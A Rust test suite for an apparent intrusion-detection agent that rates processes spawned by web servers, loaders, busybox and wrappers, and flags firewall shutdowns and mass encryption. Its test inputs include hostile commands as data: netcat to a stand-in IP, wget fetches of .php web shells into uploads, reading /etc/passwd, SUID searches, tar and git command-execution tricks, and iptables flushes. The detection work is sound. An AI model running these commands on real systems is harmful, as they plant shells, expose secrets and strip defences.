    fn programs_the_web_server_is_meant_to_run() {
        // Bugzilla and the like: once each, whatever they are asked.
        let mut m = Memory::default();
        let mut run = |exe: &str, pid: u32| {
            let perl = format!("/usr/bin/perl -T {}", exe);
            let mut script = p(pid, 40, exe, &perl);
            script.name = "index.cgi".into();
            let by_perl = p(pid, 40, "/usr/bin/perl", &perl);
            let all = [script, by_perl].map(|p| captured(p, &[apache()]));
            let f = found(&all, &mut m);
            f.iter().map(|f| f.severity).collect::<Vec<_>>()
        };
        let cgi = "/var/www/html/bugs/index.cgi";
        assert_eq!(run(cgi, 100), [Severity::Medium]);
        assert!(run(cgi, 101).is_empty() && run(cgi, 102).is_empty());
        let shell = "/var/www/html/uploads/x.cgi";
        assert_eq!(run(shell, 103)[0], Severity::High);
        assert_eq!(run(shell, 104)[0], Severity::High, "never known");
    }

    #[test]
    fn what_only_starts_another_program() {
        let timeout = p(50, 40, "/usr/bin/timeout", "timeout 5 id");
        let xargs = p(51, 50, "/usr/bin/xargs", "xargs id");
        let above = |v: &[&ProcInfo]| -> Vec<ProcInfo> { v.iter().map(|p| (*p).clone()).collect() };
        let (web, bash) = (apache(), p(40, 1, "/usr/bin/bash", "-bash"));
        let run = |exe: &str, cmd: &str, by: &[ProcInfo]| {
            let f = judged(exe, cmd, by, &mut Memory::default());
            f.first().map(|f| f.1)
        };
        for by in [
            above(&[&timeout, &web]),
            above(&[&xargs, &timeout, &web]),
            above(&[&p(52, 40, "/bin/busybox", "timeout 5 id"), &web]),
        ] {
            assert_eq!(run("/usr/bin/id", "id", &by), HIGH);
            assert_eq!(run("/usr/bin/python3.11", "python3 -c x", &by), HIGH);
            assert_eq!(run("/usr/bin/convert", "convert a b", &by), MEDIUM);
        }
        assert_eq!(run("/usr/bin/id", "id", &above(&[&timeout, &bash])), None);
        // What it starts is judged, so that is enough.
        assert_eq!(severity("/usr/bin/timeout", "timeout 5 convert a b"), None);
        // (It may be gone too soon to be seen.)
        for cmd in ["xargs id", "timeout -k 3 5 /usr/bin/id", "flock /run/x id"] {
            let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
            assert_eq!(severity(&exe, cmd), HIGH, "{}", cmd);
        }
        assert_eq!(severity("/usr/bin/flock", "flock /run/id convert a"), None);
        assert_eq!(severity("/usr/bin/nice", "nice -n 5 convert id"), None);
        assert_eq!(severity("/usr/bin/timeout", ""), MEDIUM, "not known what");
        assert_eq!(severity("/usr/bin/env", "env"), MEDIUM, "shows secrets");
        assert_eq!(severity("/usr/bin/sudo", "sudo -n id"), HIGH);
        // Both are seen: one finding.
        for (t, pid) in [
            ("timeout 5 id", 60),
            ("xargs id", 60),
            ("", 60),
            ("env id", 50),
        ] {
            let exe = match t.split(' ').next() {
                Some("xargs") => "/usr/bin/xargs",
                Some("env") => "/usr/bin/env",
                _ => "/usr/bin/timeout",
            };
            let first = p(50, 40, exe, t);
            let by = match pid {
                50 => above(&[&web]),
                _ => above(&[&first, &web]),
            };
            let id = captured(p(pid, 50, "/usr/bin/id", "id"), &by);
            let first = captured(first, &above(&[&web]));
            let f = found(&[first, id], &mut Memory::default());
            assert_eq!(f.len(), 1, "{}", t);
            assert!(f[0].title.contains("/usr/bin/id"), "{}", f[0].title);
        }
        // A shell became the launcher: then it is the shell's.
        let sh = captured(
            p(50, 40, "/usr/bin/dash", "sh -c timeout 5 id"),
            &above(&[&web]),
        );
        let id = captured(p(60, 50, "/usr/bin/id", "id"), &above(&[&timeout, &web]));
        assert!(found(&[sh, id], &mut Memory::default()).is_empty());
    }

    #[test]
    fn what_the_loader_starts() {
        let ld = "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2";
        for (cmd, want) in [
            ("ld.so /usr/bin/id", HIGH),
            (
                "ld.so --library-path /lib --argv0 convert /usr/bin/id -u",
                HIGH,
            ),
            ("ld.so /var/www/html/uploads/notes.txt", HIGH),
            ("ld.so uploads/notes.txt", HIGH),
            ("ld.so /usr/bin/python3.11 -c x", HIGH),
            ("ld.so /usr/bin/dash -c id", HIGH),
            ("ld.so /usr/bin/convert a b", MEDIUM),
            // A service's own programs have no need for this.
            ("ld.so /usr/sbin/sendmail -t", MEDIUM),
            ("", MEDIUM),
        ] {
            assert_eq!(severity(ld, cmd), want, "{}", cmd);
        }
        let mut m = Memory::default();
        let mut run = |cmd: &str| found(&[captured(p(9, 40, ld, cmd), &[apache()])], &mut m);
        let f = run("ld.so /usr/bin/convert a b").remove(0);
        assert!(f.title.contains("/usr/bin/convert") && f.detail.contains("dynamic loader"));
        assert_eq!(f.evidence["loader"], ld);
        assert!(run("ld.so /usr/bin/convert c d").is_empty());
        assert_eq!((run("").len(), run("").len()), (1, 1), "never learned");
        let bash = [p(40, 1, "/usr/bin/bash", "-bash")];
        assert!(judged(ld, "ld.so /usr/bin/id", &bash, &mut Memory::default()).is_empty());
        assert!(is_loader("/lib/ld-musl-x86_64.so.1") && !is_loader("/usr/bin/ld"));
    }

    #[test]
    fn busybox_is_what_it_is_called() {
        let exe = "/bin/busybox";
        for (cmd, want) in [
            ("id", HIGH),
            ("busybox id", HIGH),
            ("busybox nc 192.0.2.1 1", HIGH),
            ("gzip a", MEDIUM),
            ("", MEDIUM),
            // proc.service_shell's
            ("sh -c id", None),
            ("busybox sh -c id", None),
        ] {
            assert_eq!(severity(exe, cmd), want, "{}", cmd);
        }
        let mut m = Memory::default();
        let mut run = |cmd: &str| {
            let f = judged(exe, cmd, &[apache()], &mut m);
            f.len()
        };
        assert_eq!((run("gzip a"), run("gzip b"), run("stat b")), (1, 0, 1));
        assert_eq!((run(""), run("")), (1, 1), "never learned");
        let c = captured(p(9, 40, exe, ""), &[apache()]);
        let f = found(&[c], &mut Memory::default()).remove(0);
        assert!(f.detail.contains("could not be read"), "{}", f.detail);
    }

    #[test]
    fn nothing_is_said_that_was_not_seen() {
        for exe in ["/usr/bin/perl", "/usr/bin/php8.2", "/usr/bin/python3.11"] {
            let c = captured(p(9, 40, exe, ""), &[apache()]);
            let f = found(&[c], &mut Memory::default()).remove(0);
            assert_eq!(f.severity, Severity::Medium);
            assert!(f.detail.contains("could not be read"), "{}", f.detail);
            assert!(!f.detail.contains("pipe"), "{}", f.detail);
        }
        // Its name is enough.
        assert_eq!(severity("/usr/bin/id", ""), HIGH);
        // A script with "#!" has its own name, and no arguments.
        let mut c = captured(
            p(
                9,
                40,
                "/usr/bin/python3.11",
                "/usr/bin/python3 /srv/app/x.py",
            ),
            &[apache()],
        );
        c.p.name = "x.py".into();
        let f = found(&[c], &mut Memory::default()).remove(0);
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.title.contains("/srv/app/x.py"));
    }

    #[test]
    fn code_that_is_no_file() {
        for (exe, cmd) in [
            ("/usr/bin/python3.11", "python3 -W ignore -c x"),
            ("/usr/bin/python3.11", "python3 -cx"),
            ("/usr/bin/python3.11", "python3 -u -"),
            ("/usr/bin/python3.11", "python3 -m http.server 80"),
            ("/usr/bin/lua5.4", "lua5.4 -"),
            ("/usr/bin/php8.2", "php -d display_errors=1 -r x"),
            ("/usr/bin/perl", "perl -I /srv/lib -e x"),
            ("/usr/bin/node-18", "node --eval x"),
            ("/usr/bin/perl", "perl -I /tmp /srv/app/x.pl"),
            ("/usr/bin/python3.11", "python3 /tmp/x.py"),
            ("/usr/bin/git", "git -c core.sshCommand=id fetch ssh://a/b"),
            (
                "/usr/bin/tar",
                "tar cf /dev/null x --checkpoint-action=exec=id",
            ),
            ("/usr/bin/gawk", "gawk BEGIN {system(\"id\")}"),
        ] {
            assert_eq!(severity(exe, cmd), HIGH, "{}", cmd);
        }
        for (exe, cmd) in [
            (
                "/usr/bin/python3.11",
                "python3 /srv/app/x.py -c /tmp/in.png",
            ),
            (
                "/usr/bin/php8.2",
                "php -d memory_limit=1G /var/www/html/artisan x",
            ),
            ("/usr/bin/node-18", "node /srv/app/render.js -e"),
            ("/usr/bin/python3.11", "python3 /opt/files/bin/x.py"),
            ("/usr/bin/python3.11", "python3 -m weasyprint a b"),
            ("/usr/bin/git", "git -c safe.directory=* log"),
            ("/usr/bin/gawk", "gawk {print $1} /srv/x"),
        ] {
            assert_eq!(severity(exe, cmd), MEDIUM, "{}", cmd);
        }
    }

    #[test]
    fn a_known_program_that_brings_something() {
        let mut m = Memory::default();
        let mut new = |exe: &str, cmd: &str| {
            let c = captured(p(9, 40, exe, cmd), &[apache()]);
            let f = found(&[c], &mut m);
            f.first()
                .map(|f| f.detail.contains("not with something like"))
        };
        let (first, again) = (Some(false), Some(true));
        let wget = "/usr/bin/wget";
        assert_eq!(new(wget, "wget -q -O - https://api.example.com/x"), first);
        // An API is called, a picture is kept: all in a day's work.
        for quiet in [
            "wget -q -O - https://api.example.com/y",
            "wget -q -O - https://other.example.com/y",
            "wget",
        ] {
            assert_eq!(new(wget, quiet), None, "{}", quiet);
        }
        let photo = "wget -O /var/www/html/uploads/1.jpg https://cdn.example.com/1";
        assert_eq!(new(wget, photo), again);
        assert_eq!(new(wget, &photo.replace("/1", "/2")), None);
        for bad in [
            "wget -O /var/www/html/uploads/x.php https://cdn.example.com/1",
            "wget -O /var/www/html/uploads/1.jpg https://192.0.2.9/1",
            "wget -O/tmp/x https://192.0.2.10/1",
            "wget -O shell.php https://cdn.example.com/1",
        ] {
            assert_eq!(new(wget, bad), again, "{}", bad);
            assert_eq!(new(wget, bad), None, "{}", bad);
        }
        let cp = "/usr/bin/cp";
        assert_eq!(new(cp, "cp /srv/a.png /var/www/html/a.png"), first);
        assert_eq!(new(cp, "cp /srv/b.png /var/www/html/b.png"), None);
        assert_eq!(new(cp, "cp /srv/b.png /var/www/html/b.php"), again);
        // One that fetches from anywhere is known for that, but not for
        // scripts.
        let curl = |i: usize| format!("curl -o /srv/cache/{} https://h{}.example.net/", i, i);
        let told = (0..40).filter(|i| {
            let host = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUV".as_bytes()[*i];
            let cmd = curl(*i).replace("https://h", &format!("https://{}", host as char));
            new("/usr/bin/curl", &cmd).is_some()
        });
        assert_eq!(told.count(), ADDRESSES);
        let bad = "curl -o /var/www/html/x.php https://192.0.2.77/";
        assert_eq!(new("/usr/bin/curl", bad), again);
        // Not a tool: what it is given is its work.
        let convert = "/usr/bin/convert";
        assert_eq!(new(convert, "convert a.png b.png"), first);
        assert_eq!(new(convert, "convert a.png /var/www/html/x.php"), None);
        // A script is opened, and what runs it: known by one name.
        let thumb = "/usr/local/bin/thumb";
        let cmd = "/usr/bin/python3 /usr/local/bin/thumb a.jpg";
        assert_eq!(new(thumb, cmd), first);
        assert_eq!(new("/usr/bin/python3.13", cmd), None);
    }

    #[test]
    fn a_package_script_is_not_the_service() {
        for (name, exe) in [
            ("nginx.postinst", "/var/lib/dpkg/info/nginx.postinst"),
            ("apache2.postins", "/var/lib/dpkg/info/apache2.postinst"),
            ("lighttpd.prerm", ""),
            ("apache2.prerm", "/usr/bin/perl"),
            ("nginx", "/var/lib/dpkg/tmp.ci/preinst"),
            ("apache2-2.4.71-", ""),
            ("nginx-1.2.trigg", "/bin/busybox"),
        ] {
            let mut by = p(40, 7, exe, "");
            by.name = name.into();
            for id in ["/usr/bin/id", "/usr/sbin/invoke-rc.d"] {
                let f = judged(id, id, std::slice::from_ref(&by), &mut Memory::default());
                assert!(f.is_empty(), "{} {}", name, exe);
            }
        }
        // Calling itself that does not help the real one.
        let mut by = apache();
        by.name = "apache2.postins".into();
        assert_eq!(
            judged("/usr/bin/id", "id", &[by], &mut Memory::default()).len(),
            1
        );
    }

    #[cfg(unix)]
    #[test]
    fn who_can_change_a_file() {
        // (This process stands for the service. Root's tests can do more.)
        let me = ProcInfo {
            pid: std::process::id(),
            ..Default::default()
        };
        assert_eq!(whose_is(&me, "/not/there"), Whose::Unknown);
        assert_eq!(whose_is(&me, "relative"), Whose::Unknown);
        let ls = std::fs::canonicalize("/bin/ls").unwrap();
        assert_eq!(whose_is(&me, ls.to_str().unwrap()), Whose::Roots);
        let d = std::fs::canonicalize(std::env::temp_dir()).unwrap();
        let f = d.join(format!("tripvex-whose-{}", std::process::id()));
        std::fs::write(&f, "x").unwrap();
        assert_ne!(whose_is(&me, f.to_str().unwrap()), Whose::Roots);
        std::fs::remove_file(&f).unwrap();
    }

    #[test]
    fn what_a_web_server_starts_itself() {
        let apache = [p(40, 1, "/usr/sbin/apache2", "apache2 -DFOREGROUND")];
        let fpm = [p(41, 1, "/usr/sbin/php-fpm8.2", "php-fpm: pool www")];
        let high = vec![(SERVICE_RULE.to_string(), Severity::High)];
        let medium = vec![(SERVICE_RULE.to_string(), Severity::Medium)];
        for (exe, cmd) in [
            ("/usr/bin/id", "/usr/bin/id"),
            ("/usr/bin/python3.11", "python3 -c import os"),
            ("/usr/bin/perl", "perl -MIO -e x"),
            ("/usr/bin/php8.2", "php -r x"),
            ("/usr/bin/python3.11", "python3"),
            ("/var/www/html/uploads/img", "/var/www/html/uploads/img 3"),
            ("/usr/bin/find", "find /usr -perm -4000"),
            ("/usr/bin/cat", "cat /etc/passwd"),
            ("/usr/bin/crontab", "crontab -"),
        ] {
            for service in [&apache, &fpm] {
                assert_eq!(
                    judged(exe, cmd, service, &mut Memory::default()),
                    high,
                    "{}",
                    cmd
                );
            }
        }
        // What an application needs for its work: once.
        let mut m = Memory::default();
        assert_eq!(
            judged("/usr/bin/convert", "convert a.png b.jpg", &apache, &mut m),
            medium
        );
        assert!(judged("/usr/bin/convert", "convert c.png d.jpg", &apache, &mut m).is_empty());
        let artisan = "php /srv/app/artisan queue:work";
        assert_eq!(judged("/usr/bin/php8.2", artisan, &apache, &mut m), medium);
        assert!(judged("/usr/bin/php8.2", artisan, &apache, &mut m).is_empty());
        for (exe, cmd) in [
            ("/usr/sbin/apache2", "apache2 -k start"),
            ("/usr/bin/rotatelogs", "rotatelogs /var/log/x 86400"),
            ("/usr/sbin/sendmail", "sendmail -t -i"),
            ("/usr/lib/cgi-bin/x", "x"),
            ("/usr/bin/dash", "sh -c id"),
        ] {
            assert!(judged(exe, cmd, &apache, &mut m).is_empty(), "{}", cmd);
        }
        let mut c = Config::default();
        c.allow.process_names.push("id".into());
        let id = captured(p(100, 40, "/usr/bin/id", "id"), &apache);
        assert!(Starts::default()
            .judge_with(&c, ALL, &[id], &mut m, false, &whose)
            .is_empty());
        // Not a service: a package's script for one, and somebody's shell.
        let script = [p(
            40,
            1,
            "/usr/bin/dash",
            "/bin/sh /var/lib/dpkg/info/nginx.postinst configure",
        )];
        assert!(judged("/usr/bin/id", "id", &script, &mut m).is_empty());
        let bash = [p(40, 1, "/usr/bin/bash", "-bash")];
        assert!(judged("/usr/bin/id", "id", &bash, &mut m).is_empty());
        // A database starts its own programs all the time.
        let db = [p(40, 1, "/usr/lib/postgresql/15/bin/postgres", "postgres")];
        assert!(judged("/usr/bin/gzip", "gzip x", &db, &mut m).is_empty());
        assert_eq!(judged("/usr/bin/whoami", "whoami", &db, &mut m), high);
    }

    #[test]
    fn what_a_shell_of_a_service_runs_is_the_shells() {
        let apache = [p(40, 1, "/usr/sbin/apache2", "apache2")];
        let sh = captured(p(50, 40, "/usr/bin/dash", "sh -c id"), &apache);
        let mut id = captured(p(50, 40, "/usr/bin/id", "id"), &apache);
        id.p.start = sh.p.start;
        let mut s = Starts::default();
        let mut m = Memory::default();
        let f = s.judge_with(&Config::default(), ALL, &[sh, id], &mut m, false, &whose);
        assert!(f.is_empty(), "{:?}", f);
    }

    #[test]
    fn a_script_and_what_runs_it_are_one_finding() {
        let (py, x) = ("/usr/bin/python3.13", "/var/www/app/x.cgi");
        let cmd = "/usr/bin/python3 /var/www/app/x.cgi id";
        for (first, then) in [("", cmd), (cmd, ""), (cmd, cmd)] {
            let start = |exe: &str, cmd: &str| captured(p(50, 40, exe, cmd), &[apache()]);
            let both = [start(x, first), start(py, then)];
            let f = found(&both, &mut Memory::default());
            assert_eq!(f.len(), 1, "{:?} {:?}", first, then);
            assert_eq!(f[0].severity, Severity::High);
            // Its interpreter alone, and then it: that is worse.
            let mut m = Memory::default();
            let a = found(&[start(py, cmd)], &mut m);
            let b = found(&[start(x, cmd)], &mut m);
            assert_eq!(
                (a[0].severity, b[0].severity),
                (Severity::Medium, Severity::High)
            );
            assert_ne!(a[0].key, b[0].key);
        }
    }

    #[test]
    fn a_firewall_that_is_switched_off() {
        let bash = [p(40, 7, "/usr/bin/bash", "-bash")];
        let rated = |exe: &str, cmd: &str, above: &[ProcInfo]| {
            judged(exe, cmd, above, &mut Memory::default())
                .into_iter()
                .find(|(r, _)| r == FIREWALL_RULE)
                .map(|(_, s)| s)
        };
        let off = |exe: &str, cmd: &str, above: &[ProcInfo]| {
            rated(exe, cmd, above) == Some(Severity::Medium)
        };
        let ipt = "/usr/sbin/xtables-nft-multi";
        for (exe, cmd) in [
            (ipt, "iptables -F"),
            (ipt, "iptables -F INPUT"),
            (ipt, "iptables -P INPUT ACCEPT"),
            (ipt, "ip6tables --flush"),
            (ipt, "iptables -I INPUT -j ACCEPT"),
            (ipt, "iptables -I INPUT 1 -j ACCEPT"),
            ("/usr/sbin/nft", "nft flush ruleset"),
            ("/usr/sbin/nft", "nft delete table inet filter"),
            (
                "/usr/bin/python3.11",
                "/usr/bin/python3 /usr/sbin/ufw disable",
            ),
            (
                "/usr/bin/python3.11",
                "/usr/bin/python3 -Es /usr/sbin/ufw --force reset",
            ),
            ("/usr/sbin/ufw", "ufw default allow incoming"),
            ("/usr/bin/systemctl", "systemctl stop firewalld.service"),
            ("/usr/bin/systemctl", "systemctl disable --now nftables"),
        ] {
            assert!(off(exe, cmd, &bash), "{}", cmd);
        }
        for cmd in [
            "iptables -A INPUT -p tcp --dport 443 -j ACCEPT",
            "iptables -I INPUT -s 192.0.2.1 -j ACCEPT",
            "iptables -t nat -F DOCKER",
            "iptables -F MYCHAIN",
            "iptables -P INPUT DROP",
            "iptables -L -n",
        ] {
            assert!(!off(ipt, cmd, &bash), "{}", cmd);
        }
        // These open it only if the rules around them allow it.
        for (exe, cmd) in [
            (ipt, "iptables -I INPUT -p tcp -j ACCEPT"),
            (ipt, "iptables -R INPUT 3 -j ACCEPT"),
            (ipt, "iptables -D INPUT -j DROP"),
            (ipt, "iptables-restore /root/rules"),
            ("/usr/sbin/nft", "nft insert rule ip filter INPUT accept"),
            ("/usr/sbin/nft", "nft -f /etc/nftables.conf"),
        ] {
            assert_eq!(rated(exe, cmd, &bash), Some(Severity::Low), "{}", cmd);
        }
        for (exe, cmd) in [
            ("/usr/sbin/nft", "nft list ruleset"),
            (
                "/usr/bin/python3.11",
                "/usr/bin/python3 /usr/sbin/ufw status",
            ),
            (
                "/usr/bin/python3.11",
                "/usr/bin/python3 /usr/sbin/ufw reload",
            ),
            ("/usr/bin/python3.11", "python3 /home/ann/ufw disable"),
            ("/usr/sbin/ufw", "ufw default allow outgoing"),
            ("/usr/bin/dash", "/bin/sh /etc/init.d/nginx stop"),
            ("/usr/bin/dash", "/bin/sh /etc/init.d/ufw restart"),
        ] {
            assert_eq!(rated(exe, cmd, &bash), None, "{}", cmd);
        }
        // Somebody who may not do it.
        for user in ["alice", "container-uid:0", "100000", ""] {
            let mut p = p(50, 40, ipt, "iptables -F");
            p.user = user.into();
            assert!(firewall(&p, &[]).is_none(), "{}", user);
            // (Not known whose it was: that is no finding, but a look.)
            assert_eq!(changes_firewall(&p), user.is_empty(), "{}", user);
            let mut gone = self::p(50, 0, "/usr/sbin/xtables-nft-multi", "");
            (gone.name, gone.user) = ("xtables-nft-mul".into(), user.into());
            assert_eq!(changes_firewall(&gone), user.is_empty(), "{}", user);
        }
        let ufw = p(
            50,
            40,
            "/usr/bin/python3.11",
            "python3 /usr/sbin/ufw enable",
        );
        assert!(changes_firewall(&ufw));
        let script = p(50, 40, "/usr/bin/dash", "/bin/sh /etc/init.d/ufw stop");
        assert!(changes_firewall(&script));
        assert!(!off("/usr/bin/systemctl", "systemctl stop nginx", &bash));
        assert!(!off(
            "/usr/bin/systemctl",
            "systemctl restart firewalld",
            &bash
        ));
        let docker = [p(40, 1, "/usr/bin/dockerd", "dockerd")];
        assert!(!off(ipt, "iptables -F", &docker));
        assert!(!off(
            ipt,
            "iptables -F",
            &[p(1, 0, "/usr/lib/systemd/systemd", "/sbin/init")]
        ));
        assert!(off(
            ipt,
            "iptables -F",
            &[p(1, 0, "/usr/bin/bash", "bash /start.sh")]
        ));
    }

    #[test]
    fn programs_that_encrypt_a_file() {
        let of = |cmd: &str| {
            let exe = format!("/usr/bin/{}", cmd.split(' ').next().unwrap());
            encrypts(&p(1, 0, &exe, cmd))
        };
        for yes in [
            "openssl enc -aes-256-cbc -k k -in a -out a.locked",
            "openssl enc -e -a -pbkdf2 -chacha20 -in a -out a.locked",
            "openssl enc -des3 -in a -out a.locked",
            "openssl aes-256-cbc -in a -out a.locked",
            "openssl smime -encrypt -aes256 -in a -out a.p7m x.pem",
            "openssl cms -encrypt -in a -out a.cms x.pem",
            "gpg --batch -c --passphrase x a",
            "gpg --yes -er ann@example.com a",
            "gpg -o a.gpg --encrypt --recipient ann@example.com a",
            "gpg --multifile --encrypt -r ann",
            "age -r age1xyz -o a.age a",
            "ccrypt -K k a",
            "7z a -pSECRET a.7z a",
            "7za u -mhe=on -pSECRET a.7z a",
            "zip -P x a.zip a",
            "zip -r -e a.zip d",
        ] {
            assert!(of(yes), "{}", yes);
        }
        for no in [
            "openssl enc -d -aes-256-cbc -k k -in a.locked -out a",
            "openssl enc -base64 -in a -out a.b64",
            "openssl enc -a -A -in a",
            "openssl base64 -in a",
            "openssl smime -verify -noverify -in a.p7s",
            "openssl smime -sign -in a -signer x.pem",
            "openssl cms -decrypt -in a -out b",
            "openssl x509 -in a -noout",
            "openssl dgst -sha256 a",
            "openssl",
            // From a pipe.
            "openssl enc -aes-256-cbc -k k -out db.sql.enc",
            "openssl enc -aes-256-cbc -k k -in - -out db.sql.enc",
            "openssl enc -aes-256-cbc -k k -in /dev/stdin -out db.sql.enc",
            "gpg --batch -e -r ann@example.com",
            "gpg --batch --passphrase-file /root/p -c -o db.sql.gpg",
            "gpg -c -o db.sql.gpg -",
            "age -r age1xyz -o db.sql.age",
            "7z a -si -pSECRET a.7z",
            "zip -P x a.zip -",
            "gpg --verify a.sig",
            "gpg -d a.gpg",
            "gpg --batch --decrypt --recipient ann a.gpg",
            "age -d -i key a.age",
            "ccrypt -d a.cpt",
            "7z x -pSECRET a.7z",
            "7z l -pSECRET a.7z",
            "zip -r a.zip a",
        ] {
            assert!(!of(no), "{}", no);
        }
    }

    #[test]
    fn what_is_waited_for_only_when_root_starts_it() {
        for yes in ["/usr/sbin/zfs", "btrfs", "/usr/sbin/lvm", "/usr/bin/borg"] {
            assert!(worth_a_wait_for_root(yes, "root"), "{}", yes);
            assert!(!worth_a_wait_for_root(yes, "ann"), "{}", yes);
        }
        // Started far too often, by root as well.
        for no in ["cat", "ls", "kill", "sh", "bash", "python3", "sleep", "rm"] {
            assert!(!worth_a_wait_for_root(no, "root"), "{}", no);
        }
    }

    #[test]
    fn one_encryption_program_after_the_other() {
        const ENC: &str = "openssl enc -aes-256-cbc -k k -in a -out a.locked";
        let many = super::super::encryption::MANY as u32;
        let run = |s: &mut Starts, m: &mut Memory, n: u32, above: &[ProcInfo]| {
            let parent = above.first().map_or(1, |a| a.pid);
            let one = |i| captured(p(1000 + i, parent, "/usr/bin/openssl", ENC), above);
            let all: Vec<Captured> = (0..n).map(one).collect();
            s.judge(&Config::default(), ALL, &all, m, false)
        };
        let script = |pid, cmd: &str| p(pid, 7, "/usr/bin/bash", cmd);
        let (mut s, mut m) = (Starts::default(), Memory::default());
        assert!(run(&mut s, &mut m, many - 1, &[script(40, "bash x.sh")]).is_empty());
        let f = run(&mut s, &mut m, 1, &[script(40, "bash x.sh")]);
        assert_eq!((f.len(), f[0].severity), (1, Severity::High));
        assert_eq!(f[0].evidence["started_by"], "bash x.sh");
        // The same command again, now and tomorrow. Another is another.
        assert!(run(&mut s, &mut m, 3 * many, &[script(40, "bash x.sh")]).is_empty());
        let mut s = Starts::default();
        assert!(run(&mut s, &mut m, many, &[script(41, "bash x.sh")]).is_empty());
        assert_eq!(
            run(&mut s, &mut m, many, &[script(42, "bash y.sh")]).len(),
            1
        );
        // Two scripts that do half of it each.
        let half = many / 2;
        assert!(run(&mut s, &mut m, half, &[script(43, "sh a.sh")]).is_empty());
        assert!(run(&mut s, &mut m, half, &[script(44, "sh b.sh")]).is_empty());
        // At a prompt: once for each shell, whatever was typed before.
        for pid in [50, 51] {
            let login = [script(pid, "-bash")];
            assert_eq!(run(&mut s, &mut m, many, &login).len(), 1);
            assert!(run(&mut s, &mut m, many, &login).is_empty());
        }
        // Each from a shell of its own.
        let perl = p(60, 7, "/usr/bin/perl", "perl x.pl");
        let mut n = 0;
        for i in 0..many {
            let sh = p(2000 + i, 60, "/bin/sh", "sh -c openssl enc ...");
            n += run(&mut s, &mut m, 1, &[sh, perl.clone()]).len();
        }
        assert_eq!(n, 1);
        // What cron or sshd was told to do.
        let cron = p(8, 1, "/usr/sbin/cron", "CRON -f");
        let sh = p(
            70,
            8,
            "/bin/sh",
            "/bin/sh -c for f in *; do openssl ...; done",
        );
        let f = run(&mut s, &mut m, many, &[sh, cron]);
        assert!(
            f[0].evidence["started_by"].contains("for f in *"),
            "{:?}",
            f[0]
        );
        // What is written down has no password in it.
        run(
            &mut s,
            &mut m,
            many,
            &[script(80, "bash x.sh --password hunter")],
        );
        let m = serde_json::to_string(&m).unwrap();
        assert!(m.contains("bash x.sh") && !m.contains("hunter"), "{}", m);
    }

    #[test]
    fn new_processes_where_the_kernel_says_nothing() {
        let mut s = Polled::default();
        let a = p(10, 1, "/usr/bin/a", "a");
        let b = p(11, 10, "/usr/bin/b", "b");
        assert_eq!(s.fresh(std::slice::from_ref(&a), &[]).len(), 1);
        let new = s.fresh(&[a.clone(), b.clone()], &[]);
        assert_eq!(
            (new.len(), new[0].p.pid, new[0].ancestors[0].pid),
            (1, 11, 10)
        );
        assert!(s.fresh(&[a, b], &[]).is_empty());
    }

    /// Whatever stands there, it must not stop the agent.
    #[test]
    fn anything_can_be_read() {
        anything::texts(include_str!("starts.rs"), |r, t| {
            let name = r.of(&[
                "ld-linux-x86-64.so.2",
                "busybox",
                "coreutils",
                "env",
                "timeout",
                "python3",
                "sh",
                "openssl",
            ]);
            let p = anything::process(r, name, t);
            arguments(&p);
            behind_loader(&p);
            called(&p);
            encrypts(&p);
            package_script(&p);
        });
    }
}
